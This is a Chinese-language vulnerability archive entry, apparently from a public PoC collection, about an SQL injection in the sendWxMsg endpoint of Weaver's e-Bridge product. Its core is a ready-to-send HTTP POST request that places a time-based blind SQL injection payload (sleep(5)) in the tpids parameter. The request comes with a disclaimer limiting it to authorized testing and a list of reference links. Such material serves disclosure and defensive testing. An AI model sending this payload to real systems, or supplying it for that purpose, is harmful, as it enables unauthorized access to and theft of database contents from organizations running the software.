---
title: 泛微云桥 e-Bridge sendWxMsg 接口存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 泛微
product: 泛微云桥eBridge
published: '2026-03-06'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2026-10916.html
biupoc_url: https://poc.biu.life/ti/3rNVNMwPZVytp4QQ8gZ-Zbr46XGtF-K7KjydyX5zkBuzqdzdt7qmKQMjTwVau0gtQGx3hJd9s_gd6OileItnt5pL2YW-nZtyHfCLuBb55u2OitdS0TM
references:
- https://www.gm7.org/archives/95672
- https://zone.ci/secarticles/wx/527872.html
- https://ddpoc.com/DVB-2026-10916.html
- https://cn-sec.com/archives/5066629.html
- https://www.gm7.org/archives/49034
- https://cn-sec.com/archives/5212502.html
- https://www.gm7.org/archives/95913
- https://security.zone.ci/secarticles/wx/511053.html
- https://cn-sec.com/archives/5067053.html
---

# 泛微云桥 e-Bridge sendWxMsg 接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3rNVNMwPZVytp4QQ8gZ-Zbr46XGtF-K7KjydyX5zkBuzqdzdt7qmKQMjTwVau0gtQGx3hJd9s_gd6OileItnt5pL2YW-nZtyHfCLuBb55u2OitdS0TM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：泛微云桥eBridge
- **收录日期**：2026-03-06
- **PoC 状态**：Public

## 描述

泛微云桥 e-Bridge sendWxMsg 接口存在SQL注入漏洞，攻击者可获取数据库敏感信息

## PoC

```http
POST /wxthirdapi/sendWxMsg HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

userids=-1&tpids=1%27+or+%28select+%2A+from+%28select+sleep%285%29%29x%29+or+%27x%27%3D%27x
```

独立文件：[`pocs/2026/2026_泛微云桥-e-bridge-sendwxmsg-接口存在sql注入漏洞.http`](../../pocs/2026/2026_泛微云桥-e-bridge-sendwxmsg-接口存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2026-10916.html
- https://www.gm7.org/archives/95672
- https://zone.ci/secarticles/wx/527872.html
- https://ddpoc.com/DVB-2026-10916.html
- https://cn-sec.com/archives/5066629.html
- https://www.gm7.org/archives/49034
- https://cn-sec.com/archives/5212502.html
- https://www.gm7.org/archives/95913
- https://security.zone.ci/secarticles/wx/511053.html
- https://cn-sec.com/archives/5067053.html
